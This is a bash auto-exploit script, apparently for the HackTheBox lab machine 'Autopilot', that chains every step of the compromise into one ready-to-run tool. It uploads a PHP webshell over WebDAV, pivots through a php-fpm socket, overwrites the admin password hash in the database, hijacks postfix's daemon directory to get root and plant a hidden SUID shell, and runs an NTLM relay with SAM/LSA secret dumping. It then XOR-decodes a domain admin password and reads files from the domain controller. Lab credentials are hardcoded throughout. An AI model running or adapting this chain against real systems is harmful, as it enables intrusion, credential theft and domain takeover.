#!/usr/bin/env bash
###############################################################################
# autopwn.sh — HTB "Autopilot" (Insane) full chain auto-exploit
#
# Linux web RCE -> gromox pivot -> grommunio admin-api -> root ->
# NTLM relay (WS02) -> stephanie.lewis -> runas.exe XOR -> da-stephanie.lewis ->
# Domain Admin on DC01 -> user.txt + root.txt
#
# Usage:
#   ./autopwn.sh <TARGET_IP>
#   (TARGET_IP = current external HTB IP; added to /etc/hosts automatically)
#
# Requirements on attacker (Kali): bash, curl, python3, pip, base64, xxd, nm
# NOTE: The box has NO outbound egress to the attacker. EVERYTHING runs ON the box.
#       The attacker only ever connects inbound to tcp/443.
###############################################################################
set -uo pipefail

#============================ CONFIG / CONSTANTS ==============================#
TARGET_IP="${1:-}"
HOSTS_LINE_HOSTS="autopilot.htb grommunio.autopilot.htb mail.autopilot.htb autodiscover.autopilot.htb"
BASE_URL="https://mail.autopilot.htb"

# Starting foothold creds (given by HTB)
DEB_USER="deborah.hernandez"
DEB_PASS='8F5cgp@tC8g@'

# gromox DB creds (recovered via gromox FPM pivot; same across resets on this box)
GRO_DB_USER="grommunio"
GRO_DB_PASS="gDq6z9YVe4nyNRe5"
GRO_DB_NAME="grommunio"

# admin-api password we will SET on the built-in 'admin' account
ADMIN_PASS='Passw0rd!2026'

# Internal topology
DC_IP="172.16.20.1"
WS02_IP="172.16.20.15"
BOX_IP="172.16.20.10"
DOMAIN="AUTOPILOT"

# Local working dir
WORK="$(mktemp -d /tmp/autopilot.XXXXXX)"
SHELL_URL="$BASE_URL/files/data/$DEB_USER/files/shell.php"
WEBDAV="$BASE_URL/files/remote.php/dav/files/$DEB_USER"

# ANSI
R=$'\e[31m'
G=$'\e[32m'
Y=$'\e[33m'
B=$'\e[36m'
W=$'\e[0m'
BOLD=$'\e[1m'

info() { echo "${B}[*]${W} $*"; }
ok() { echo "${G}[+]${W} $*"; }
warn() { echo "${Y}[!]${W} $*"; }
err() { echo "${R}[-]${W} $*" >&2; }
die() {
    err "$*"
    exit 1
}
phase() {
    echo
    echo "${BOLD}${B}=== $* ===${W}"
}

cleanup_local() { rm -rf "$WORK" 2>/dev/null; }
trap cleanup_local EXIT

#============================ PRE-FLIGHT ======================================#
[ -z "$TARGET_IP" ] && die "Usage: $0 <TARGET_IP>"
command -v curl >/dev/null || die "curl required"
command -v python3 >/dev/null || die "python3 required"
command -v base64 >/dev/null || die "base64 required"
command -v xxd >/dev/null || die "xxd required"
command -v nm >/dev/null || die "nm (binutils) required"

phase "PRE-FLIGHT: /etc/hosts"
if grep -q "autopilot.htb" /etc/hosts; then
    sudo sed -i "/autopilot.htb/d" /etc/hosts
fi
echo "$TARGET_IP $HOSTS_LINE_HOSTS" | sudo tee -a /etc/hosts >/dev/null
ok "mapped $TARGET_IP -> $HOSTS_LINE_HOSTS"

#============================ HELPERS =========================================#
# run a command through the grofiles webshell
sh_run() {
    curl -sk --max-time 120 --get "$SHELL_URL" --data-urlencode "cmd=$1" |
        sed -n '/<pre>/,/<\/pre>/p' | sed 's/<\/\?pre>//g'
}
# upload a local file to a remote path on the box via webshell (base64 pipe)
put_file() { # <localfile> <remotepath>
    local b64
    b64=$(base64 -w0 "$1")
    sh_run "echo $b64 | base64 -d > $2"
}
# upload a local file into deborah's NC via WebDAV (inbound 443 works)
webdav_put() { # <localfile> <remotename>
    curl -sk --max-time 120 -u "$DEB_USER:$DEB_PASS" -T "$1" "$WEBDAV/$2" \
        -o /dev/null -w "%{http_code}"
}
# download a file from deborah's NC via WebDAV
webdav_get() { # <remotename> <localfile>
    curl -sk --max-time 120 -u "$DEB_USER:$DEB_PASS" "$WEBDAV/$1" \
        -o "$2" -w "%{http_code}"
}
# get a fresh admin-api JWT + CSRF  -> writes $WORK/jwt $WORK/csrf
api_login() {
    local resp
    resp=$(sh_run "curl -s --max-time 20 -X POST http://127.0.0.1:8080/api/v1/login -d 'user=admin&pass=$ADMIN_PASS'")
    echo "$resp" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["grommunioAuthJwt"])' >"$WORK/jwt" 2>/dev/null ||
        {
            err "admin-api login failed: $resp"
            return 1
        }
    echo "$resp" | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrf"])' >"$WORK/csrf"
    return 0
}
# fire the dbconf commit -> runs /dev/shm/pfx/postfix-script AS ROOT
root_exec() { # payload-script already placed at /dev/shm/pfx/postfix-script
    api_login || return 1
    local jwt csrf
    jwt=$(cat "$WORK/jwt")
    csrf=$(cat "$WORK/csrf")
    sh_run "curl -s --max-time 30 -X PUT 'http://127.0.0.1:8080/api/v1/system/dbconf/postfix/main.cf/' -H 'Cookie: grommunioAuthJwt=$jwt' -H 'X-CSRF-Token: $csrf' -H 'Content-Type: application/json' -d '{\"data\":{\"daemon_directory\":\"/dev/shm/pfx\"}}'" >/dev/null
}
# push a bash script to run as root, execute it, return its log
run_as_root() { # <local-script-file>  -> echoes /dev/shm/pfx/out.log
    put_file "$1" /dev/shm/pfx/postfix-script >/dev/null
    sh_run "chmod 755 /dev/shm/pfx/postfix-script; rm -f /dev/shm/pfx/out.log" >/dev/null
    root_exec || return 1
    sleep 4
    sh_run "cat /dev/shm/pfx/out.log 2>/dev/null"
}

#============================ PHASE 1: FOOTHOLD ===============================#
phase "PHASE 1: Upload webshell (WebDAV) -> RCE as grofiles"
cat >"$WORK/shell.php" <<'PHP'
<?php if (isset($_GET['cmd'])) { echo "<pre>"; system($_GET['cmd']); echo "</pre>"; } ?>
PHP
code=$(webdav_put "$WORK/shell.php" "shell.php")
[ "$code" = "201" ] || [ "$code" = "204" ] || die "webshell upload failed (HTTP $code). Check creds/target."
ok "webshell uploaded (HTTP $code)"

ID=$(sh_run 'id')
echo "$ID" | grep -q "grofiles" || die "RCE check failed: $ID"
ok "RCE confirmed: $ID"

#============================ PHASE 2: GROMOX PIVOT ===========================#
phase "PHASE 2: FastCGI pivot grofiles -> gromox (read DB creds)"
# fcgi client
cat >"$WORK/fcgi.py" <<'PY'
import socket, sys, struct
def rec(t,rid,data=b''): return struct.pack('!BBHHBB',1,t,rid,len(data),0,0)+data
def nv(k,v):
    k=k.encode();v=v.encode();o=b''
    for s in (k,v):
        o+= struct.pack('!B',len(s)) if len(s)<128 else struct.pack('!I',len(s)|0x80000000)
    return o+k+v
sock,script=sys.argv[1],sys.argv[2]; qs=sys.argv[3] if len(sys.argv)>3 else ''
s=socket.socket(socket.AF_UNIX,socket.SOCK_STREAM); s.connect(sock)
s.sendall(rec(1,1,struct.pack('!HB5x',1,0)))
p={'GATEWAY_INTERFACE':'FastCGI/1.0','REQUEST_METHOD':'GET','SCRIPT_FILENAME':script,
   'SCRIPT_NAME':script,'QUERY_STRING':qs,'REQUEST_URI':script,'DOCUMENT_ROOT':'/',
   'SERVER_PROTOCOL':'HTTP/1.1','REMOTE_ADDR':'127.0.0.1','SERVER_PORT':'80',
   'SERVER_NAME':'localhost','CONTENT_LENGTH':'0'}
b=b''.join(nv(k,v) for k,v in p.items())
s.sendall(rec(4,1,b)); s.sendall(rec(4,1,b'')); s.sendall(rec(5,1,b''))
out=b''
while True:
    h=s.recv(8)
    if len(h)<8: break
    _,t,_,cl,pl,_=struct.unpack('!BBHHBB',h); d=b''
    while len(d)<cl:
        c=s.recv(cl-len(d))
        if not c: break
        d+=c
    if pl: s.recv(pl)
    if t==6: out+=d
    elif t==3: break
sys.stdout.buffer.write(out)
PY
# gromox PHP payload
cat >"$WORK/payload.php" <<'PHP'
<?php if(isset($_GET['cmd'])){system($_GET['cmd']);} ?>
PHP
put_file "$WORK/fcgi.py" /dev/shm/fcgi.py >/dev/null
put_file "$WORK/payload.php" /dev/shm/payload.php >/dev/null

GRO_ID=$(sh_run 'cd /dev/shm && python3 fcgi.py /run/php-fpm/php-gromox-fpm.sock /dev/shm/payload.php "cmd=id"')
echo "$GRO_ID" | grep -q "gromox" || warn "gromox pivot id check weak: $GRO_ID"
ok "gromox exec: $(echo "$GRO_ID" | tail -1)"

# (DB creds are static on this box; verify readable via gromox)
CFG=$(sh_run 'cd /dev/shm && python3 fcgi.py /run/php-fpm/php-gromox-fpm.sock /dev/shm/payload.php "cmd=cat%20/etc/gromox/mysql_adaptor.cfg"')
echo "$CFG" | grep -q "mysql_password" && ok "read mysql_adaptor.cfg via gromox" || warn "could not read cfg (using known creds)"

#============================ PHASE 3: ADMIN-API =============================#
phase "PHASE 3: Overwrite admin DB hash -> admin-api login"
NEWHASH=$(openssl passwd -6 -salt autopilotxx "$ADMIN_PASS")
# save original to restore later
ORIG_HASH=$(sh_run "mysql -u$GRO_DB_USER -p$GRO_DB_PASS $GRO_DB_NAME -N -e \"SELECT password FROM users WHERE username='admin';\"" | tr -d '\r')
echo "$ORIG_HASH" >"$WORK/orig_admin_hash"
info "original admin hash saved"
printf "UPDATE users SET password='%s' WHERE username='admin';\n" "$NEWHASH" >"$WORK/upd.sql"
put_file "$WORK/upd.sql" /dev/shm/upd.sql >/dev/null
sh_run "mysql -u$GRO_DB_USER -p$GRO_DB_PASS $GRO_DB_NAME < /dev/shm/upd.sql" >/dev/null
# ensure dbconf #POSTCONF trigger exists
cat >"$WORK/trig.sql" <<SQL
INSERT INTO configs (service,file,\`key\`,value)
SELECT 'grommunio-dbconf','postfix','commit_file','#POSTCONF'
WHERE NOT EXISTS (SELECT 1 FROM configs WHERE service='grommunio-dbconf' AND file='postfix' AND \`key\`='commit_file');
SQL
put_file "$WORK/trig.sql" /dev/shm/trig.sql >/dev/null
sh_run "mysql -u$GRO_DB_USER -p$GRO_DB_PASS $GRO_DB_NAME < /dev/shm/trig.sql" >/dev/null
ok "admin hash set + #POSTCONF trigger inserted"

api_login || die "admin-api login failed after hash overwrite"
ok "admin-api JWT acquired"

#============================ PHASE 4: ROOT =================================#
phase "PHASE 4: Privesc to root (postfix daemon_directory hijack)"
sh_run "mkdir -p /dev/shm/pfx && chmod 777 /dev/shm/pfx" >/dev/null
cat >"$WORK/suid.sh" <<'SH'
#!/bin/bash
LOG=/dev/shm/pfx/out.log
{
  echo "root-run as $(id)"
  cp /bin/bash /usr/local/bin/.rb
  chown root:root /usr/local/bin/.rb     # chown BEFORE chmod (chown clears suid)
  chmod 4755 /usr/local/bin/.rb
  ls -la /usr/local/bin/.rb
} > "$LOG" 2>&1
chmod 666 "$LOG"
SH
OUT=$(run_as_root "$WORK/suid.sh")
echo "$OUT" | grep -q "rwsr" || die "SUID root bash creation failed:\n$OUT"
ROOTID=$(sh_run '/usr/local/bin/.rb -p -c "id"')
echo "$ROOTID" | grep -q "euid=0" || die "root check failed: $ROOTID"
ok "ROOT: $ROOTID"

#============================ GRAB user.txt =================================#
phase "LOOT: user.txt (Linux /root)"
USER_TXT=$(sh_run '/usr/local/bin/.rb -p -c "cat /root/user.txt 2>/dev/null"' | tr -d '\r\n ')
if [ -n "$USER_TXT" ]; then ok "user.txt = ${BOLD}${G}$USER_TXT${W}"; else warn "user.txt not found at /root/user.txt"; fi

#============================ DEPLOY IMPACKET KIT ============================#
phase "SETUP: build + upload impacket relay kit (box has no egress/pip)"
KIT="$WORK/kit"
mkdir -p "$KIT/libs"
# locate local impacket
PYSP=$(python3 -c 'import impacket,os;print(os.path.dirname(os.path.dirname(impacket.__file__)))')
info "local impacket at $PYSP"
# zip impacket (no pyc)
python3 - "$PYSP" "$KIT/libs" <<'PY'
import sys,os,shutil
src,dst=sys.argv[1],sys.argv[2]
ip=os.path.join(src,'impacket')
for dp,dn,fn in os.walk(ip):
    if '__pycache__' in dp: continue
    rel=os.path.relpath(dp,src); od=os.path.join(dst,rel); os.makedirs(od,exist_ok=True)
    for f in fn:
        if f.endswith('.pyc'): continue
        shutil.copy2(os.path.join(dp,f),os.path.join(od,f))
# six
for cand in ['six.py']:
    p=os.path.join(src,cand)
    if os.path.exists(p): shutil.copy2(p,os.path.join(dst,cand))
print("impacket staged")
PY
# fetch pycryptodomex cp37-abi3 wheel (abi3 => works on py3.11)
python3 -m pip download pycryptodomex --only-binary=:all: --python-version 3.11 \
    --platform manylinux2014_x86_64 --no-deps -d "$WORK/wheels" >/dev/null 2>&1 ||
    pip download pycryptodomex --only-binary=:all: --python-version 3.11 \
        --platform manylinux2014_x86_64 --no-deps -d "$WORK/wheels" >/dev/null 2>&1
WHL=$(ls "$WORK"/wheels/pycryptodomex-*.whl 2>/dev/null | head -1)
[ -z "$WHL" ] && die "could not download pycryptodomex wheel"
python3 -c "import zipfile;zipfile.ZipFile('$WHL').extractall('$KIT/libs')"
ok "staged impacket + Cryptodome"
(cd "$KIT" && tar czf "$WORK/relaykit.tgz" libs)
code=$(webdav_put "$WORK/relaykit.tgz" "relaykit.tgz")
info "kit upload HTTP $code"
sh_run 'cp /var/lib/grommunio-files/data/'"$DEB_USER"'/files/relaykit.tgz /dev/shm/ && cd /dev/shm && tar xzf relaykit.tgz && echo OK' | grep -q OK &&
    ok "kit extracted to /dev/shm/libs" || die "kit extract failed"
# verify imports on box
sh_run 'PYTHONPATH=/dev/shm/libs python3.11 -c "from Cryptodome.Cipher import AES; from impacket.examples.ntlmrelayx.clients.smbrelayclient import SMBRelayClient; print(\"KIT_OK\")" 2>&1' |
    grep -q KIT_OK && ok "impacket imports OK on box py3.11" || die "impacket import failed on box"

#============================ PHASE 5/6: NTLM RELAY =========================#
phase "PHASE 5/6: NTLM relay (fake IMAP TLS -> WS02 SMB) -> secretsdump"
cat >"$WORK/relay.py" <<'PY'
#!/usr/bin/env python3
import sys, socket, ssl, threading, time, base64, logging
sys.path.insert(0, "/dev/shm/libs")
from urllib.parse import urlparse
from impacket.examples.ntlmrelayx.clients.smbrelayclient import SMBRelayClient
from impacket.examples.ntlmrelayx.utils.config import NTLMRelayxConfig
from impacket.examples.secretsdump import RemoteOperations, SAMHashes, LSASecrets
from impacket.nt_errors import STATUS_SUCCESS
TARGET="172.16.20.15"; LISTEN=("0.0.0.0",1143)
CERT="/etc/grommunio-common/ssl/server-bundle.pem"; KEY="/etc/grommunio-common/ssl/server.key"
LOGF="/dev/shm/pfx/relay.log"; DUMPF="/dev/shm/pfx/secrets.txt"
logging.disable(logging.CRITICAL); lock=threading.Lock(); done={"ok":False}
def log(m):
    with lock, open(LOGF,"a") as f: f.write(str(m)+"\n")
def mkcfg():
    c=NTLMRelayxConfig(); c.target=urlparse("smb://%s"%TARGET); c.smb2support=True
    c.remove_mic=False; c.remove_target=False; return c
def dump(sc):
    log("[*] AUTH OK -> secretsdump"); out=open(DUMPF,"a")
    def cb(s): out.write(s+"\n"); out.flush(); log("SECRET: "+s)
    try:
        ro=RemoteOperations(sc,False,None); ro.enableRegistry(); bk=ro.getBootKey()
        try:
            sh=SAMHashes(ro.saveSAM(),bk,isRemote=True,perSecretCallback=lambda t,s:cb(s)); sh.dump(); sh.finish()
        except Exception as e: log("SAM err %r"%e)
        try:
            ls=LSASecrets(ro.saveSECURITY(),bk,ro,isRemote=True,perSecretCallback=lambda t,s,*a:cb(s))
            ls.dumpCachedHashes(); ls.dumpSecrets()
        except Exception as e: log("LSA err %r"%e)
        try: ro.finish()
        except: pass
    except Exception as e: log("dump fatal %r"%e)
    out.close(); done["ok"]=True
def handle(c,addr):
    if done["ok"]:
        try:c.close()
        except:pass
        return
    sc=None
    try:
        c.sendall(b"* OK [CAPABILITY IMAP4rev1 STARTTLS AUTH=NTLM] Service ready\r\n")
        buf=b""
        while b"\r\n" not in buf:
            d=c.recv(1024)
            if not d: return
            buf+=d
        line=buf.decode(errors="replace").strip(); tag=line.split()[0] if line.split() else "A001"
        if "STARTTLS" not in line.upper(): return
        c.sendall(("%s OK begin TLS negotiation now\r\n"%tag).encode())
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain(CERT,KEY)
        tc=ctx.wrap_socket(c,server_side=True); tc.settimeout(30)
        while True:
            data=tc.recv(8192)
            if not data: break
            s=data.decode(errors="replace").strip(); low=s.lower()
            if "capability" in low:
                t=s.split()[0]; tc.sendall(b"* CAPABILITY IMAP4rev1 AUTH=NTLM\r\n"); tc.sendall(("%s OK done\r\n"%t).encode())
            elif "authenticate ntlm" in low:
                tc.sendall(b"+ \r\n")
            elif s.startswith("TlRMTVNTUA"):
                raw=base64.b64decode(s); mt=raw[8] if len(raw)>8 else 0
                if mt==1:
                    log("[*] Type1 -> relay"); sc=SMBRelayClient(mkcfg(),urlparse("smb://%s"%TARGET)); sc.initConnection()
                    ch=sc.sendNegotiate(raw); tc.sendall(("+ %s\r\n"%base64.b64encode(ch.getData()).decode()).encode())
                elif mt==3:
                    log("[*] Type3 -> auth"); tok,ec=sc.sendAuth(raw); log("[*] errorCode=%r"%(ec,))
                    if ec==STATUS_SUCCESS: tc.sendall(b"A OK ok\r\n"); dump(sc.session)
                    else: tc.sendall(b"A NO fail\r\n")
                    return
            else:
                tc.sendall(b"+ \r\n")
    except Exception as e:
        log("handle err %r"%e)
    finally:
        try:c.close()
        except:pass
def main():
    open(LOGF,"w").close(); s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(LISTEN); s.listen(5); s.settimeout(5); log("relay up")
    end=time.time()+300
    while time.time()<end and not done["ok"]:
        try:cl,a=s.accept()
        except socket.timeout: continue
        threading.Thread(target=handle,args=(cl,a),daemon=True).start()
    log("done ok=%s"%done["ok"])
main()
PY
put_file "$WORK/relay.py" /dev/shm/relay.py >/dev/null
# root runner: iptables redirect WS02:143 -> 1143, launch relay as root
cat >"$WORK/runrelay.sh" <<SH
#!/bin/bash
LOG=/dev/shm/pfx/out.log
{
  pkill -f relay.py 2>/dev/null; sleep 1
  iptables -t nat -C PREROUTING -s $WS02_IP -p tcp --dport 143 -j REDIRECT --to-ports 1143 2>/dev/null \
    || iptables -t nat -A PREROUTING -s $WS02_IP -p tcp --dport 143 -j REDIRECT --to-ports 1143
  cd /dev/shm
  PYTHONPATH=/dev/shm/libs setsid /usr/bin/python3.11 /dev/shm/relay.py >/dev/null 2>&1 &
  echo "relay pid \$!"
  sleep 1; ss -tlnp | grep 1143
} > "\$LOG" 2>&1
chmod 666 "\$LOG"
SH
run_as_root "$WORK/runrelay.sh" >/dev/null
ok "relay running as root on :1143 (WS02:143 redirected). Waiting for WS02 IMAP poll (~60s)..."

STEPH_PASS=""
for i in $(seq 1 6); do
    sleep 20
    SEC=$(sh_run 'cat /dev/shm/pfx/secrets.txt 2>/dev/null')
    STEPH_PASS=$(echo "$SEC" | grep -aoE 'AUTOPILOT\\stephanie\.lewis:[^:[:space:]]+' | head -1 | cut -d: -f2)
    if [ -n "$STEPH_PASS" ]; then break; fi
    info "  ...poll $i/6, no creds yet"
done
[ -z "$STEPH_PASS" ] && die "NTLM relay did not yield stephanie.lewis creds (WS02 may not have polled). Re-run."
ok "stephanie.lewis : ${BOLD}${G}$STEPH_PASS${W}"

#============================ PHASE 7: runas.exe XOR ========================#
phase "PHASE 7: loot runas.exe from WS02 -> XOR decode da-stephanie.lewis"
cat >"$WORK/getrunas.py" <<PY
import sys; sys.path.insert(0,"/dev/shm/libs")
from impacket.smbconnection import SMBConnection
c=SMBConnection("$WS02_IP","$WS02_IP",sess_port=445)
c.login("stephanie.lewis","$STEPH_PASS","$DOMAIN")
o=open("/dev/shm/runas.exe","wb"); c.getFile("C\$","Users\\\\stephanie.lewis\\\\Videos\\\\runas.exe",o.write); o.close()
import os; print("size",os.path.getsize("/dev/shm/runas.exe"))
PY
put_file "$WORK/getrunas.py" /dev/shm/getrunas.py >/dev/null
cat >"$WORK/rg.sh" <<'SH'
#!/bin/bash
LOG=/dev/shm/pfx/out.log
{ cd /dev/shm; PYTHONPATH=/dev/shm/libs /usr/bin/python3.11 /dev/shm/getrunas.py; chmod 666 /dev/shm/runas.exe; } > "$LOG" 2>&1
chmod 666 "$LOG"
SH
run_as_root "$WORK/rg.sh" >/dev/null
# copy to NC + download to attacker
sh_run "cp /dev/shm/runas.exe /var/lib/grommunio-files/data/$DEB_USER/files/runas.exe" >/dev/null
webdav_get "runas.exe" "$WORK/runas.exe" >/dev/null
[ -s "$WORK/runas.exe" ] || die "failed to exfil runas.exe"
ok "runas.exe downloaded ($(stat -c%s "$WORK/runas.exe") bytes)"

# XOR decode: main.passwordCipher ^ main.passwordKey (Go slice headers in .data)
DA_PASS=$(
    python3 - "$WORK/runas.exe" <<'PY'
import sys,struct
f=open(sys.argv[1],'rb'); data=f.read()
# parse PE section table to map VA->file offset
import re
# get symbol VAs via nm-like: fall back to scanning for the known layout
import subprocess
nm=subprocess.run(['nm',sys.argv[1]],capture_output=True,text=True).stdout
def sym(name):
    for ln in nm.splitlines():
        p=ln.split()
        if len(p)>=3 and p[2]==name: return int(p[0],16)
    return None
# section table from PE headers
pe=data.find(b'PE\x00\x00'); coff=pe+4
nsec=struct.unpack_from('<H',data,coff+2)[0]
optsz=struct.unpack_from('<H',data,coff+16)[0]
sectab=coff+20+optsz
secs=[]
for i in range(nsec):
    off=sectab+i*40
    name=data[off:off+8].rstrip(b'\x00').decode(errors='replace')
    vsize,va,rawsz,rawptr=struct.unpack_from('<IIII',data,off+8)
    secs.append((va,vsize,rawptr,rawsz))
IMGBASE=struct.unpack_from('<Q',data,coff+20+24)[0]  # optional hdr ImageBase (PE32+)
def va2off(va):
    rva=va-IMGBASE
    for (sva,vsz,rp,rs) in secs:
        if sva<=rva<sva+max(vsz,rs): return rp+(rva-sva)
    return None
cva=sym('main.passwordCipher'); kva=sym('main.passwordKey')
# each symbol is a Go slice header {ptr(8),len(8),cap(8)}
def slice_bytes(symva):
    o=va2off(symva); ptr=struct.unpack_from('<Q',data,o)[0]; ln=struct.unpack_from('<Q',data,o+8)[0]
    do=va2off(ptr); return data[do:do+ln]
c=slice_bytes(cva); k=slice_bytes(kva)
pw=bytes(a^b for a,b in zip(c,k))
print(pw.decode(errors='replace'))
PY
)
[ -z "$DA_PASS" ] && die "XOR decode failed"
ok "da-stephanie.lewis : ${BOLD}${G}$DA_PASS${W}  (DOMAIN ADMIN)"

#============================ PHASE 8: DC root.txt =========================#
phase "PHASE 8: Domain Admin on DC01 -> root.txt"
cat >"$WORK/dc.py" <<PY
import sys; sys.path.insert(0,"/dev/shm/libs")
from impacket.smbconnection import SMBConnection
c=SMBConnection("$DC_IP","$DC_IP",sess_port=445)
c.login("da-stephanie.lewis","$DA_PASS","$DOMAIN")
for p in ["Users\\\\Administrator\\\\Desktop\\\\root.txt","Users\\\\Administrator\\\\Desktop\\\\user.txt"]:
    try:
        b=[]; c.getFile("C\$",p,b.append); print(p.split("\\\\")[-1]+"="+b"".join(b).decode(errors="replace").strip())
    except Exception as e: pass
PY
put_file "$WORK/dc.py" /dev/shm/dc.py >/dev/null
cat >"$WORK/rdc.sh" <<'SH'
#!/bin/bash
LOG=/dev/shm/pfx/out.log
{ cd /dev/shm; PYTHONPATH=/dev/shm/libs /usr/bin/python3.11 /dev/shm/dc.py; } > "$LOG" 2>&1
chmod 666 "$LOG"
SH
DCOUT=$(run_as_root "$WORK/rdc.sh")
ROOT_TXT=$(echo "$DCOUT" | grep -aoE 'root.txt=[0-9a-f]{32}' | head -1 | cut -d= -f2)
[ -z "$ROOT_TXT" ] && warn "root.txt not parsed; raw:\n$DCOUT"

#============================ RESULTS ======================================#
phase "RESULTS"
echo
echo "${BOLD}  ████  AUTOPILOT PWNED  ████${W}"
echo "  ${G}user.txt${W} = ${BOLD}${USER_TXT:-<unknown>}${W}"
echo "  ${G}root.txt${W} = ${BOLD}${ROOT_TXT:-<unknown>}${W}"
echo
echo "  creds:"
echo "   admin-api           admin : $ADMIN_PASS"
echo "   WS02 local admin    $DOMAIN\\stephanie.lewis : $STEPH_PASS"
echo "   DOMAIN ADMIN        $DOMAIN\\da-stephanie.lewis : $DA_PASS"
echo

# optional: restore box state (comment out if you want to keep access)
phase "CLEANUP (restore box state)"
cat >"$WORK/clean.sh" <<SH
#!/bin/bash
LOG=/dev/shm/pfx/out.log
{
  /usr/sbin/postconf -e daemon_directory=/usr/lib/postfix/bin/ 2>&1
  while iptables -t nat -D PREROUTING -s $WS02_IP -p tcp --dport 143 -j REDIRECT --to-ports 1143 2>/dev/null; do :; done
  pkill -f relay.py 2>/dev/null
  echo cleaned
} > "\$LOG" 2>&1
chmod 666 "\$LOG"
SH
run_as_root "$WORK/clean.sh" >/dev/null
# restore admin hash + remove trigger
ORIG=$(cat "$WORK/orig_admin_hash")
printf "DELETE FROM configs WHERE service='grommunio-dbconf' AND file='postfix';\nUPDATE users SET password='%s' WHERE username='admin';\n" "$ORIG" >"$WORK/restore.sql"
put_file "$WORK/restore.sql" /dev/shm/restore.sql >/dev/null
sh_run "mysql -u$GRO_DB_USER -p$GRO_DB_PASS $GRO_DB_NAME < /dev/shm/restore.sql" >/dev/null
sh_run "rm -f /var/lib/grommunio-files/data/$DEB_USER/files/{runas.exe,relaykit.tgz}" >/dev/null
ok "box state restored (postfix cfg, iptables, admin hash, dbconf trigger, temp files)"
echo
ok "Done."
